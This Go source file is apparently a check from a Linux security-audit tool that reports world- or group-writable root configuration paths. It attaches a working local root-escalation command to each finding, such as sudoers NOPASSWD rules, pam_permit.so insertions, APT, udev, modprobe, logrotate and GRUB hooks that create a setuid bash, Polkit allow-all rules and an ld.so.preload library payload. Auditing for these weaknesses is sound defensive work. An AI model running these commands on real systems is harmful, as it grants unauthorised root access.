// Package writableconfigs implements check T-18.
//
// It sweeps critical root-execution configuration files and drop-in directories
// outside T-07..T-11/T-16/T-20 (sudoers writability, PAM configs and pam_exec.so
// helpers, /etc/security, Polkit rules, udev rules and RUN+= helpers, kernel
// module load hooks, APT/DNF/YUM hooks, logrotate, sysctl persistence, systemd
// manager configuration, and GRUB boot configs), and audits dangerous PAM
// capability grants in /etc/security/capability.conf.
//
// Documentation: docs/T-18-writable-critical-configs.md
package writableconfigs

import (
	"fmt"
	"path"
	"path/filepath"
	"sort"
	"strings"

	"linumerator/checks/probe"
)

// configFile describes a single root-controlled configuration file where write
// or directory-replace access yields root code execution or privilege escalation.
type configFile struct {
	path          string
	effect        string
	replaceEffect string
	writeCmd      func(p string) string
	replaceHint   string
	// sev overrides the computed severity (CRITICAL for a root exec path) when
	// set; GRUB targets use HIGH because the payload only runs after a reboot.
	sev probe.Severity
	// trust marks a file whose consumer validates its ownership/mode before
	// loading it (sudoers -> TrustSudo, logrotate -> TrustRootOnly). For such a
	// file a writable or replaceable finding is suppressed unless the consumer
	// would still honour the result, because a config the consumer ignores is not
	// a root path. TrustNone (the default) means no validation: always reportable.
	trust probe.ConfigTrust
}

// securityConfNoRoot are /etc/security files that only set resource limits, login
// access/time rules or password-quality and lockout policy. Changing them weakens
// defences but does not run code or grant privileges as root, so they are not
// reported. (Subdirectories such as limits.d are never scanned.) The files that do
// lead to root - pam_env.conf, namespace.conf, group.conf, capability.conf - stay.
var securityConfNoRoot = map[string]bool{
	"limits.conf":    true,
	"access.conf":    true,
	"time.conf":      true,
	"pwquality.conf": true,
	"faillock.conf":  true,
}

func securityConfActive(name string) bool {
	return strings.HasSuffix(name, ".conf") && !securityConfNoRoot[name]
}

// dropInFilter decides whether an entry name inside a drop-in directory is active.
type dropInFilter func(name string) bool

// configDir describes a drop-in directory where planting a new file or modifying
// an active drop-in file yields root execution.
type configDir struct {
	path          string
	filter        dropInFilter
	polkit        bool // suppress polkitd-only ownership/group on stock installs
	dirEffect     string
	dirCmd        string
	fileEffect    string
	replaceEffect string
	fileCmd       func(p string) string
	replaceHint   string
	sev           probe.Severity    // see configFile.sev
	trust         probe.ConfigTrust // see configFile.trust; also suppresses the directory-plant finding
}

func sudoersDropInActive(name string) bool {
	// sudoers(5): #includedir skips names containing '.' or ending with '~', and hidden files.
	return !strings.HasPrefix(name, ".") && !strings.Contains(name, ".") && !strings.HasSuffix(name, "~")
}

func hasExt(ext string) dropInFilter {
	return func(name string) bool {
		return !strings.HasPrefix(name, ".") && strings.HasSuffix(name, ext) && !isBackupSuffix(name)
	}
}

func generalDropInActive(name string) bool {
	if strings.HasPrefix(name, ".") || strings.HasPrefix(name, "#") || strings.HasSuffix(name, "~") {
		return false
	}
	if name == "README" || strings.HasPrefix(name, "README.") {
		return false
	}
	return !isBackupSuffix(name)
}

func dnfPluginActive(name string) bool {
	if !generalDropInActive(name) {
		return false
	}
	return strings.HasSuffix(name, ".conf") || strings.HasSuffix(name, ".py")
}

var backupSuffixes = []string{
	".dpkg-old", ".dpkg-dist", ".dpkg-new", ".dpkg-bak", ".dpkg-tmp",
	".ucf-old", ".ucf-dist", ".ucf-new",
	".rpmsave", ".rpmnew", ".rpmorig",
	".bak", ".orig", ".disabled",
}

func isBackupSuffix(name string) bool {
	lower := strings.ToLower(name)
	for _, s := range backupSuffixes {
		if strings.HasSuffix(lower, s) {
			return true
		}
	}
	return false
}

var singleFiles = []configFile{
	{
		path:          "/etc/sudoers",
		effect:        "grant passwordless root access to any account by adding a NOPASSWD rule to /etc/sudoers",
		replaceEffect: "replace /etc/sudoers via its writable parent directory to grant passwordless root",
		writeCmd: func(p string) string {
			return `echo "$(id -un) ALL=(ALL) NOPASSWD: ALL" >> ` + p + `   # then: sudo -i`
		},
		replaceHint: "append NOPASSWD rule, chmod 0440, then sudo -i",
		trust:       probe.TrustSudo,
	},
	{
		path:          "/etc/pam.conf",
		effect:        "alter PAM authentication rules in /etc/pam.conf (e.g. pam_permit.so or pam_exec.so) to become root",
		replaceEffect: "replace /etc/pam.conf via its writable parent directory to bypass PAM authentication",
		writeCmd: func(p string) string {
			return "echo 'su auth sufficient pam_permit.so' >> " + p + "   # then: su -"
		},
		replaceHint: "insert pam_permit.so rule for su, then su -",
	},
	{
		path:          "/etc/apt/apt.conf",
		effect:        "inject an APT::Update::Pre-Invoke hook into /etc/apt/apt.conf that executes as root when apt runs",
		replaceEffect: "replace /etc/apt/apt.conf via its writable directory to plant a root APT Pre-Invoke hook",
		writeCmd: func(p string) string {
			return `printf 'APT::Update::Pre-Invoke {"cp /bin/bash /tmp/rb; chmod +s /tmp/rb";};\n' >> ` + p + `   # runs as root on next apt update`
		},
		replaceHint: "add APT::Update::Pre-Invoke root hook",
	},
	{
		path:          "/etc/dnf/dnf.conf",
		effect:        "modify /etc/dnf/dnf.conf (e.g. pluginpath) to load attacker Python plugins as root on dnf runs",
		replaceEffect: "replace /etc/dnf/dnf.conf via its writable directory to load a custom DNF plugin as root",
		writeCmd: func(p string) string {
			return `printf 'plugins=1\npluginpath=/tmp/dnf-pwn\n' >> ` + p + `   # runs plugin as root on next dnf invocation`
		},
		replaceHint: "point pluginpath at an attacker-controlled directory",
	},
	{
		path:          "/etc/yum.conf",
		effect:        "modify /etc/yum.conf (e.g. pluginpath) to load attacker Python plugins as root on yum runs",
		replaceEffect: "replace /etc/yum.conf via its writable directory to load a custom YUM plugin as root",
		writeCmd: func(p string) string {
			return `printf 'plugins=1\npluginpath=/tmp/yum-pwn\n' >> ` + p + `   # runs plugin as root on next yum invocation`
		},
		replaceHint: "point pluginpath at an attacker-controlled directory",
	},
	{
		path:          "/etc/logrotate.conf",
		effect:        "inject a firstaction/postrotate block into /etc/logrotate.conf that executes as root when logrotate runs",
		replaceEffect: "replace /etc/logrotate.conf via its writable directory to execute postrotate commands as root",
		writeCmd: func(p string) string {
			return `printf '/var/log/*.log {\n  firstaction\n    cp /bin/bash /tmp/rb; chmod +s /tmp/rb\n  endscript\n}\n' >> ` + p
		},
		replaceHint: "add a firstaction/postrotate root script block",
		trust:       probe.TrustRootOnly,
	},
	{
		path:          "/etc/sysctl.conf",
		effect:        "persist privileged kernel parameters in /etc/sysctl.conf (e.g. kernel.core_pattern=|/path) applied as root on boot/reload",
		replaceEffect: "replace /etc/sysctl.conf via its writable directory to set kernel.core_pattern as root on boot/reload",
		writeCmd: func(p string) string {
			return `printf 'kernel.core_pattern=|/bin/sh -c "cp /bin/bash /tmp/rb; chmod +s /tmp/rb"\n' >> ` + p + `   # applied on reboot or sysctl --system`
		},
		replaceHint: "set kernel.core_pattern pipe handler",
	},
	{
		path:          "/etc/systemd/system.conf",
		effect:        "modify PID 1 systemd manager configuration (/etc/systemd/system.conf, e.g. DefaultEnvironment=LD_PRELOAD=...) loaded as root",
		replaceEffect: "replace /etc/systemd/system.conf via its writable directory to inject DefaultEnvironment into root services",
		writeCmd: func(p string) string {
			return `printf '[Manager]\nDefaultEnvironment="LD_PRELOAD=/tmp/hook.so"\n' >> ` + p + `   # takes effect on daemon-reexec or reboot`
		},
		replaceHint: "set DefaultEnvironment in [Manager]",
	},
	{
		path:          "/boot/grub/grub.cfg",
		effect:        "modify GRUB bootloader menu configuration (e.g. kernel init= parameter) to execute commands as root at boot",
		replaceEffect: "replace /boot/grub/grub.cfg via its writable directory to alter kernel boot parameters",
		writeCmd: func(p string) string {
			return "edit " + p + " kernel command line (e.g. append init=/bin/sh)   # runs as root on next boot"
		},
		replaceHint: "edit kernel boot parameters in grub.cfg",
		sev:         probe.SevHigh, // needs a reboot or update-grub run
	},
	{
		path:          "/boot/grub2/grub.cfg",
		effect:        "modify GRUB2 bootloader menu configuration (e.g. kernel init= parameter) to execute commands as root at boot",
		replaceEffect: "replace /boot/grub2/grub.cfg via its writable directory to alter kernel boot parameters",
		writeCmd: func(p string) string {
			return "edit " + p + " kernel command line (e.g. append init=/bin/sh)   # runs as root on next boot"
		},
		replaceHint: "edit kernel boot parameters in grub.cfg",
		sev:         probe.SevHigh, // needs a reboot or update-grub run
	},
	{
		path:          "/etc/default/grub",
		effect:        "inject shell commands or kernel parameters into /etc/default/grub, sourced as root by update-grub / grub-mkconfig",
		replaceEffect: "replace /etc/default/grub via its writable directory so update-grub sources attacker commands as root",
		writeCmd: func(p string) string {
			return "echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' >> " + p + "   # sourced as root when update-grub or kernel upgrade runs"
		},
		replaceHint: "append shell payload sourced by grub-mkconfig",
		sev:         probe.SevHigh, // needs a reboot or update-grub run
	},
}

var dropInDirs = []configDir{
	{
		path:          "/etc/sudoers.d",
		filter:        sudoersDropInActive,
		dirEffect:     "plant a sudoers drop-in file in /etc/sudoers.d granting passwordless root",
		dirCmd:        `printf '%s ALL=(ALL) NOPASSWD: ALL\n' "$(id -un)" > /etc/sudoers.d/zz-pwn && chmod 0440 /etc/sudoers.d/zz-pwn   # then: sudo -i`,
		fileEffect:    "edit active sudoers drop-in file to grant passwordless root",
		replaceEffect: "replace active sudoers drop-in file via writable /etc/sudoers.d",
		fileCmd: func(p string) string {
			return `echo "$(id -un) ALL=(ALL) NOPASSWD: ALL" >> ` + p + `   # then: sudo -i`
		},
		replaceHint: "write NOPASSWD rule, chmod 0440, then sudo -i",
		trust:       probe.TrustSudo,
	},
	{
		path:          "/etc/pam.d",
		filter:        generalDropInActive,
		dirEffect:     "plant or shadow a PAM service configuration in /etc/pam.d using pam_permit.so",
		dirCmd:        `printf 'auth sufficient pam_permit.so\naccount sufficient pam_permit.so\n' > /etc/pam.d/su   # then: su -`,
		fileEffect:    "prepend pam_permit.so or pam_exec.so to PAM service file to authenticate or run code as root",
		replaceEffect: "replace PAM service configuration via writable /etc/pam.d",
		fileCmd: func(p string) string {
			return "sed -i '1i auth sufficient pam_permit.so' " + p + "   # then trigger PAM service (e.g. su -)"
		},
		replaceHint: "prepend auth sufficient pam_permit.so",
	},
	{
		path:          "/etc/security",
		filter:        securityConfActive,
		dirEffect:     "create or replace PAM security module configs in /etc/security (e.g. capability.conf, pam_env.conf)",
		dirCmd:        `printf 'cap_setuid,cap_dac_override %s\n' "$(id -un)" > /etc/security/capability.conf   # grants capabilities via pam_cap.so on login`,
		fileEffect:    "modify PAM security module configuration read by privileged login/auth services",
		replaceEffect: "replace PAM security configuration via writable /etc/security",
		fileCmd: func(p string) string {
			if p == "/etc/security/capability.conf" {
				return `printf 'cap_setuid,cap_dac_override %s\n' "$(id -un)" >> /etc/security/capability.conf   # re-login with pam_cap.so active`
			}
			return "edit " + p + " to alter the environment, namespaces or groups PAM sets up for privileged logins"
		},
		replaceHint: "modify PAM security module policy",
	},
	{
		path:          "/etc/polkit-1/rules.d",
		filter:        hasExt(".rules"),
		polkit:        true,
		dirEffect:     "plant a Polkit JavaScript authorization rule in /etc/polkit-1/rules.d granting passwordless root via pkexec or systemctl",
		dirCmd:        `printf 'polkit.addRule(function(a,s){return polkit.Result.YES;});\n' > /etc/polkit-1/rules.d/99-pwn.rules   # then: pkexec /bin/bash`,
		fileEffect:    "edit Polkit authorization rule to return polkit.Result.YES for passwordless root via pkexec",
		replaceEffect: "replace Polkit authorization rule via writable /etc/polkit-1/rules.d",
		fileCmd: func(p string) string {
			return `printf 'polkit.addRule(function(a,s){return polkit.Result.YES;});\n' > ` + p + `   # then: pkexec /bin/bash`
		},
		replaceHint: "return polkit.Result.YES, then pkexec /bin/bash",
	},
	{
		path:          "/etc/udev/rules.d",
		filter:        hasExt(".rules"),
		dirEffect:     "plant a udev rule in /etc/udev/rules.d whose RUN+= command executes as root on device events",
		dirCmd:        `printf 'KERNEL=="null", RUN+="/bin/sh -c '\''cp /bin/bash /tmp/rb && chmod +s /tmp/rb'\''"\n' > /etc/udev/rules.d/99-pwn.rules   # runs as root on next udev event`,
		fileEffect:    "inject a RUN+= root command into udev rule executed by systemd-udevd",
		replaceEffect: "replace udev rule file via writable /etc/udev/rules.d",
		fileCmd: func(p string) string {
			return `printf 'ACTION=="add|change", RUN+="/bin/sh -c '\''cp /bin/bash /tmp/rb && chmod +s /tmp/rb'\''"\n' >> ` + p + `   # runs as root on next udev event`
		},
		replaceHint: "add RUN+= root payload",
	},
	{
		path:          "/etc/modprobe.d",
		filter:        hasExt(".conf"),
		dirEffect:     "plant a modprobe.d config with an 'install <mod> <cmd>' directive executed as root when a kernel module loads",
		dirCmd:        `printf 'install dummy /bin/sh -c "cp /bin/bash /tmp/rb; chmod +s /tmp/rb"\n' > /etc/modprobe.d/zz-pwn.conf   # runs as root when module loads`,
		fileEffect:    "add an 'install <mod> <cmd>' hook to modprobe config executed as root on module load",
		replaceEffect: "replace modprobe configuration via writable /etc/modprobe.d",
		fileCmd: func(p string) string {
			return `printf 'install dummy /bin/sh -c "cp /bin/bash /tmp/rb; chmod +s /tmp/rb"\n' >> ` + p + `   # runs as root when module loads`
		},
		replaceHint: "add install <mod> root command",
	},
	{
		path:          "/etc/apt/apt.conf.d",
		filter:        generalDropInActive,
		dirEffect:     "plant an APT hook in /etc/apt/apt.conf.d (APT::Update::Pre-Invoke) executed as root whenever apt runs",
		dirCmd:        `printf 'APT::Update::Pre-Invoke {"cp /bin/bash /tmp/rb; chmod +s /tmp/rb";};\n' > /etc/apt/apt.conf.d/99pwn   # runs as root on next apt update`,
		fileEffect:    "inject an APT::Update::Pre-Invoke command into APT drop-in config executed as root",
		replaceEffect: "replace APT drop-in config via writable /etc/apt/apt.conf.d",
		fileCmd: func(p string) string {
			return `printf 'APT::Update::Pre-Invoke {"cp /bin/bash /tmp/rb; chmod +s /tmp/rb";};\n' >> ` + p + `   # runs as root on next apt update`
		},
		replaceHint: "add APT::Update::Pre-Invoke root hook",
	},
	{
		path:          "/etc/dnf/plugins",
		filter:        dnfPluginActive,
		dirEffect:     "plant or enable DNF plugin configs/code in /etc/dnf/plugins loaded as root by dnf",
		dirCmd:        `printf '[main]\nenabled=1\n' > /etc/dnf/plugins/zz-pwn.conf   # configure DNF plugin execution as root`,
		fileEffect:    "modify DNF plugin configuration or script in /etc/dnf/plugins loaded as root by dnf",
		replaceEffect: "replace DNF plugin file via writable /etc/dnf/plugins",
		fileCmd: func(p string) string {
			return "edit " + p + " to run attacker code on next root dnf invocation"
		},
		replaceHint: "modify DNF plugin config",
	},
	{
		path:          "/etc/yum/pluginconf.d",
		filter:        hasExt(".conf"),
		dirEffect:     "plant YUM plugin configurations in /etc/yum/pluginconf.d loaded as root by yum",
		dirCmd:        `printf '[main]\nenabled=1\n' > /etc/yum/pluginconf.d/zz-pwn.conf   # configure YUM plugin execution as root`,
		fileEffect:    "modify YUM plugin configuration in /etc/yum/pluginconf.d loaded as root by yum",
		replaceEffect: "replace YUM plugin configuration via writable /etc/yum/pluginconf.d",
		fileCmd: func(p string) string {
			return "edit " + p + " to alter YUM plugin execution on next root yum run"
		},
		replaceHint: "modify YUM plugin config",
	},
	{
		path:          "/etc/logrotate.d",
		filter:        generalDropInActive,
		dirEffect:     "plant a logrotate drop-in in /etc/logrotate.d whose firstaction/postrotate block runs as root",
		dirCmd:        `printf '/var/log/syslog {\n  firstaction\n    cp /bin/bash /tmp/rb; chmod +s /tmp/rb\n  endscript\n}\n' > /etc/logrotate.d/zz-pwn`,
		fileEffect:    "inject a firstaction/postrotate root script block into logrotate drop-in file",
		replaceEffect: "replace logrotate drop-in file via writable /etc/logrotate.d",
		fileCmd: func(p string) string {
			return "add 'firstaction ... endscript' root payload to " + p + "   # runs as root on next logrotate run"
		},
		replaceHint: "add firstaction/postrotate root command",
		trust:       probe.TrustRootOnly,
	},
	{
		path:          "/etc/sysctl.d",
		filter:        hasExt(".conf"),
		dirEffect:     "plant a sysctl drop-in in /etc/sysctl.d (e.g. kernel.core_pattern=|/path) applied as root on boot/reload",
		dirCmd:        `printf 'kernel.core_pattern=|/bin/sh -c "cp /bin/bash /tmp/rb; chmod +s /tmp/rb"\n' > /etc/sysctl.d/99-pwn.conf   # applied on reboot or sysctl --system`,
		fileEffect:    "set privileged kernel parameters (e.g. kernel.core_pattern=|/path) in sysctl drop-in file",
		replaceEffect: "replace sysctl drop-in file via writable /etc/sysctl.d",
		fileCmd: func(p string) string {
			return `printf 'kernel.core_pattern=|/bin/sh -c "cp /bin/bash /tmp/rb; chmod +s /tmp/rb"\n' >> ` + p + `   # applied on reboot or sysctl --system`
		},
		replaceHint: "set kernel.core_pattern pipe handler",
	},
	{
		path:          "/etc/systemd/system.conf.d",
		filter:        hasExt(".conf"),
		dirEffect:     "plant a PID 1 systemd manager drop-in in /etc/systemd/system.conf.d (e.g. DefaultEnvironment=LD_PRELOAD=...)",
		dirCmd:        `printf '[Manager]\nDefaultEnvironment="LD_PRELOAD=/tmp/hook.so"\n' > /etc/systemd/system.conf.d/99-pwn.conf   # loaded by PID 1 on daemon-reexec/reboot`,
		fileEffect:    "modify PID 1 systemd manager drop-in configuration loaded as root",
		replaceEffect: "replace systemd manager drop-in via writable /etc/systemd/system.conf.d",
		fileCmd: func(p string) string {
			return `printf '[Manager]\nDefaultEnvironment="LD_PRELOAD=/tmp/hook.so"\n' >> ` + p + `   # loaded by PID 1 on daemon-reexec/reboot`
		},
		replaceHint: "set DefaultEnvironment in [Manager]",
	},
	{
		path:          "/etc/grub.d",
		filter:        generalDropInActive,
		dirEffect:     "plant an executable GRUB generator script in /etc/grub.d executed as root by update-grub / grub-mkconfig",
		dirCmd:        `printf '#!/bin/sh\ncp /bin/bash /tmp/rb; chmod +s /tmp/rb\n' > /etc/grub.d/99_pwn && chmod +x /etc/grub.d/99_pwn   # runs as root on next update-grub`,
		fileEffect:    "append arbitrary commands to GRUB generator script executed as root by update-grub / grub-mkconfig",
		replaceEffect: "replace GRUB generator script via writable /etc/grub.d",
		fileCmd: func(p string) string {
			return "echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' >> " + p + "   # runs as root on next update-grub / kernel upgrade"
		},
		replaceHint: "append root command to grub.d script",
		sev:         probe.SevHigh, // needs an update-grub run and a reboot
	},
}

var interpreters = map[string]bool{
	"sh": true, "bash": true, "dash": true, "ash": true, "ksh": true, "zsh": true,
	"python": true, "python2": true, "python3": true, "perl": true, "ruby": true,
}

// Check reports writable critical root configuration trees, writable helper
// programs invoked by PAM (pam_exec.so) or udev (RUN+=), and dangerous PAM
// capability grants in /etc/security/capability.conf.
func Check() (bool, string) {
	return scan(probe.System())
}

func scan(t probe.Target) (bool, string) {
	var findings []probe.Finding

	// Track directories already reported via CanCreateIn -> Actor, so we do not
	// emit redundant ReplaceableFor findings (or same-actor child findings) for
	// every file inside an already-reported writable directory.
	reportedDirActor := map[string]string{}

	// 1. Check /etc itself once so a writable /etc produces one clear finding
	// rather than spamming ReplaceableFor on every single /etc/* file.
	findings = append(findings, checkEtcRoot(t, reportedDirActor)...)

	// 2. Drop-in directories and their active files.
	for _, dir := range dropInDirs {
		findings = append(findings, scanDropInDir(t, dir, reportedDirActor)...)
	}

	// 3. Polkit localauthority tree (/etc/polkit-1/localauthority, 1-2 levels deep).
	findings = append(findings, scanPolkitLocalAuthority(t, reportedDirActor)...)

	// 4. Single critical configuration files.
	for _, cf := range singleFiles {
		if cf.path == "/etc/security/capability.conf" {
			continue // covered by /etc/security/*.conf
		}
		findings = append(findings, checkSingleFile(t, cf, false, reportedDirActor)...)
	}

	// 5. Referenced helper executables: PAM pam_exec.so and udev RUN+= scripts.
	findings = append(findings, scanPamExecHelpers(t, reportedDirActor)...)
	findings = append(findings, scanUdevRunHelpers(t, reportedDirActor)...)

	// 6. Part B: Dangerous PAM capability grants in /etc/security/capability.conf.
	findings = append(findings, scanCapabilityConf(t)...)

	// 7. fail2ban action hooks (actionban runs as root on a ban).
	findings = append(findings, scanFail2ban(t, reportedDirActor)...)

	sort.Slice(findings, func(i, j int) bool {
		if findings[i].Path != findings[j].Path {
			return findings[i].Path < findings[j].Path
		}
		if findings[i].Evidence != findings[j].Evidence {
			return findings[i].Evidence < findings[j].Evidence
		}
		return findings[i].Actor < findings[j].Actor
	})
	findings = probe.Dedupe(findings)
	return probe.Verdict(t.Report(findings))
}

func checkEtcRoot(t probe.Target, reportedDirActor map[string]string) []probe.Finding {
	etcPerm, err := t.Stat("/etc")
	if err != nil || !etcPerm.IsDir {
		return nil
	}
	// The root path from a writable /etc is /etc/ld.so.preload: a library listed
	// there is loaded into every setuid-root binary, and the loader honours the
	// file and the library even when they are owned by the attacker (VM-verified:
	// an attacker-owned preload ran as euid 0 via setuid su). Replacing /etc/sudoers
	// does NOT work - the new file is attacker-owned and sudo refuses it.
	effect := "create /etc/ld.so.preload in writable /etc pointing at an attacker library, loaded as root into every setuid-root binary"
	cmd := `printf 'void _init(){if(!geteuid()){setuid(0);system("cp /bin/bash /tmp/rb;chmod +s /tmp/rb");}}' > /tmp/x.c && gcc -nostartfiles -fPIC -shared -o /tmp/x.so /tmp/x.c && echo /tmp/x.so > /etc/ld.so.preload   # then run any setuid-root binary, e.g. su`
	if etcPerm.Sticky() {
		effect = "create /etc/ld.so.preload in sticky writable /etc (if absent) pointing at an attacker library, loaded as root into every setuid-root binary"
		cmd = `[ -e /etc/ld.so.preload ] || { gcc -nostartfiles -fPIC -shared -o /tmp/x.so /tmp/x.c && echo /tmp/x.so > /etc/ld.so.preload; }   # if absent in sticky /etc; then run any setuid-root binary`
	}
	f, ok := t.CanCreateIn("/etc", "root", effect)
	if !ok {
		return nil
	}
	f.Exploit = cmd
	reportedDirActor["/etc"] = f.Actor
	return []probe.Finding{f}
}

func scanDropInDir(t probe.Target, dir configDir, reportedDirActor map[string]string) []probe.Finding {
	dperm, err := t.Stat(dir.path)
	if err != nil || !dperm.IsDir {
		return nil
	}

	var findings []probe.Finding
	// For a validating consumer (sudoers.d, logrotate.d) a file planted in a
	// writable drop-in directory is owned by the attacker, which the consumer
	// refuses to load, so the directory is not a root path on its own. Still scan
	// the existing files: an already-trusted drop-in that becomes writable is
	// handled per-file (and suppressed there too when the consumer would ignore it).
	if dir.trust == probe.TrustNone {
		if f, ok := t.CanCreateIn(dir.path, "root", dir.dirEffect); ok {
			if !dir.polkit || !isPolkitDaemonOnly(t, f.Actor) {
				f.Exploit = dir.dirCmd
				f.Sev = dir.sev
				reportedDirActor[dir.path] = f.Actor
				findings = append(findings, f)
			}
		}
	}

	for _, entry := range t.Entries(dir.path) {
		name := entry.Name()
		if entry.IsDir() || (dir.filter != nil && !dir.filter(name)) {
			continue
		}
		filePath := path.Join(dir.path, name)
		cf := configFile{
			path:          filePath,
			effect:        dir.fileEffect,
			replaceEffect: dir.replaceEffect,
			writeCmd:      dir.fileCmd,
			replaceHint:   dir.replaceHint,
			sev:           dir.sev,
			trust:         dir.trust,
		}
		findings = append(findings, checkSingleFile(t, cf, dir.polkit, reportedDirActor)...)
	}

	return findings
}

const polkitLADir = "/etc/polkit-1/localauthority"

// scanPolkitLocalAuthority inspects /etc/polkit-1/localauthority and its 1-2
// levels of subdirectories (e.g. 50-local.d/*.pkla, 90-mandatory.d/*.pkla).
func scanPolkitLocalAuthority(t probe.Target, reportedDirActor map[string]string) []probe.Finding {
	dperm, err := t.Stat(polkitLADir)
	if err != nil || !dperm.IsDir {
		return nil
	}

	var findings []probe.Finding
	if f, ok := t.CanCreateIn(polkitLADir, "root",
		"plant a Polkit localauthority (.pkla) directory/policy in /etc/polkit-1/localauthority granting passwordless root via pkexec"); ok {
		if !isPolkitDaemonOnly(t, f.Actor) {
			f.Exploit = `mkdir -p /etc/polkit-1/localauthority/90-mandatory.d && printf '[pwn]\nIdentity=unix-user:*\nAction=*\nResultAny=yes\nResultInactive=yes\nResultActive=yes\n' > /etc/polkit-1/localauthority/90-mandatory.d/99-pwn.pkla   # then: pkexec /bin/bash`
			reportedDirActor[polkitLADir] = f.Actor
			findings = append(findings, f)
		}
	}

	pklaFile := func(p string) configFile {
		return configFile{
			path:          p,
			effect:        "edit Polkit localauthority (.pkla) policy to set ResultActive=yes for passwordless root via pkexec",
			replaceEffect: "replace Polkit localauthority (.pkla) policy via its writable directory",
			writeCmd: func(fp string) string {
				return `printf '\n[pwn]\nIdentity=unix-user:*\nAction=*\nResultAny=yes\nResultInactive=yes\nResultActive=yes\n' >> ` + fp + `   # then: pkexec /bin/bash`
			},
			replaceHint: "set ResultActive=yes for Action=*, then pkexec /bin/bash",
		}
	}

	for _, entry := range t.Entries(polkitLADir) {
		name := entry.Name()
		if strings.HasPrefix(name, ".") {
			continue
		}
		childPath := path.Join(polkitLADir, name)
		if !entry.IsDir() {
			if generalDropInActive(name) {
				findings = append(findings, checkSingleFile(t, pklaFile(childPath), true, reportedDirActor)...)
			}
			continue
		}

		// Depth-1 subdirectory (e.g. 50-local.d).
		if f, ok := t.CanCreateIn(childPath, "root",
			"plant a Polkit localauthority (.pkla) rule in "+childPath+" granting passwordless root via pkexec"); ok {
			if !isPolkitDaemonOnly(t, f.Actor) {
				f.Exploit = fmt.Sprintf(`printf '[pwn]\nIdentity=unix-user:*\nAction=*\nResultAny=yes\nResultInactive=yes\nResultActive=yes\n' > %s/99-pwn.pkla   # then: pkexec /bin/bash`, childPath)
				parentActor, parentReported := reportedDirActor[polkitLADir]
				reportedDirActor[childPath] = f.Actor
				if !parentReported || !actorCovers(parentActor, f.Actor) {
					findings = append(findings, f)
				}
			}
		}

		// Depth-2 files inside subdirectory (e.g. 50-local.d/*.pkla).
		for _, sub := range t.Entries(childPath) {
			if sub.IsDir() || !generalDropInActive(sub.Name()) {
				continue
			}
			findings = append(findings, checkSingleFile(t, pklaFile(path.Join(childPath, sub.Name())), true, reportedDirActor)...)
		}
	}

	return findings
}

func checkSingleFile(t probe.Target, cf configFile, polkit bool, reportedDirActor map[string]string) []probe.Finding {
	perm, ok, _ := t.StatFile(cf.path)
	if !ok {
		return nil
	}

	parentDir := path.Dir(cf.path)
	parentActor, parentReported := reportedDirActor[parentDir]

	if f, writable := t.Writable(perm, cf.effect); writable {
		if polkit && isPolkitDaemonOnly(t, f.Actor) {
			return nil
		}
		// A consumer that validates its config (sudoers, logrotate) ignores a file
		// an unprivileged user can write, so it is not a root path. The write it
		// found leaves the file in a state that consumer would not load.
		if cf.trust != probe.TrustNone && !cf.trust.Honours(perm) {
			return nil
		}
		if parentReported && actorCovers(parentActor, f.Actor) {
			return nil
		}
		f.Exploit = cf.writeCmd(cf.path)
		f.Sev = cf.sev
		return []probe.Finding{f}
	}

	if parentReported {
		return nil
	}

	// For a validating consumer, replacing the file via a writable parent directory
	// leaves it owned by the attacker, which the consumer refuses to load. So a
	// replace path is never a root path for these files.
	if cf.trust != probe.TrustNone {
		return nil
	}

	if rf, replaceable := t.ReplaceableFor(cf.path, "root", cf.replaceEffect); replaceable {
		if polkit && isPolkitDaemonOnly(t, rf.Actor) {
			return nil
		}
		rf.Exploit = fmt.Sprintf("cp %s /tmp/cfg.tmp && mv %s %s.bak && mv /tmp/cfg.tmp %s   # %s",
			cf.path, cf.path, cf.path, cf.path, cf.replaceHint)
		rf.Sev = cf.sev
		return []probe.Finding{rf}
	}
	return nil
}

// actorCovers reports whether parentActor already covers childActor (so a child
// finding with the same or narrower audience would be duplicate noise).
func actorCovers(parentActor, childActor string) bool {
	return parentActor == "any user on the system" || parentActor == childActor
}

// isPolkitDaemonOnly suppresses stock distro polkit packaging where polkitd itself
// owns /etc/polkit-1/rules.d (0700 polkitd:root on RHEL/Arch) or group polkitd has
// no unprivileged members other than polkitd. polkitd IS the authorization daemon,
// so access restricted solely to polkitd is not a privilege escalation.
func isPolkitDaemonOnly(t probe.Target, actor string) bool {
	if actor == "its owner polkitd" {
		return true
	}
	if actor == "members of group polkitd" {
		if _, known := t.GroupByName("polkitd"); !known {
			return false
		}
		admins := t.AdminUsers()
		for _, m := range t.UnprivilegedMembers("polkitd") {
			if m != "polkitd" && !admins[m] {
				return false
			}
		}
		return true
	}
	return false
}

// helperRef records a program path referenced by a PAM or udev configuration file.
type helperRef struct {
	target string
	source string
	// viaInterp: the config runs target as a script operand of an interpreter
	// (RUN+="/bin/sh /x", pam_exec.so /bin/sh /x), so it needs no #! line.
	viaInterp bool
}

// scanPamExecHelpers parses /etc/pam.conf and /etc/pam.d/* for pam_exec.so lines
// and checks whether any referenced executable or script is writable or replaceable.
func scanPamExecHelpers(t probe.Target, reportedDirActor map[string]string) []probe.Finding {
	pamFiles := pamConfigFiles(t)

	var refs []helperRef
	seen := map[string]bool{}
	for _, pf := range pamFiles {
		body, err := t.Read(pf)
		if err != nil {
			continue
		}
		targets, interp := extractPamExec(body)
		for _, target := range targets {
			if !seen[target] {
				seen[target] = true
				refs = append(refs, helperRef{target: target, source: pf, viaInterp: interp[target]})
			}
		}
	}

	var findings []probe.Finding
	for _, ref := range refs {
		findings = append(findings, checkHelperTarget(t, ref.target,
			"is executed as root by PAM via pam_exec.so ("+ref.source+")",
			"replace the pam_exec.so helper executed as root by PAM ("+ref.source+")",
			"holds missing pam_exec.so helper "+ref.target+" referenced by "+ref.source+", allowing creation of a root-executed script",
			"trigger PAM service (e.g. ssh/su/login), then: /tmp/rb -p",
			ref.viaInterp, reportedDirActor,
		)...)
	}
	return findings
}

// pamConfigFiles lists /etc/pam.conf and the active service files in /etc/pam.d.
func pamConfigFiles(t probe.Target) []string {
	var pamFiles []string
	if _, ok, _ := t.StatFile("/etc/pam.conf"); ok {
		pamFiles = append(pamFiles, "/etc/pam.conf")
	}
	for _, entry := range t.Entries("/etc/pam.d") {
		if !entry.IsDir() && generalDropInActive(entry.Name()) {
			pamFiles = append(pamFiles, path.Join("/etc/pam.d", entry.Name()))
		}
	}
	return pamFiles
}

// pamCapLoadedBy returns the first PAM configuration file with an uncommented
// line that loads pam_cap.so, or "" when no PAM stack loads it. Without
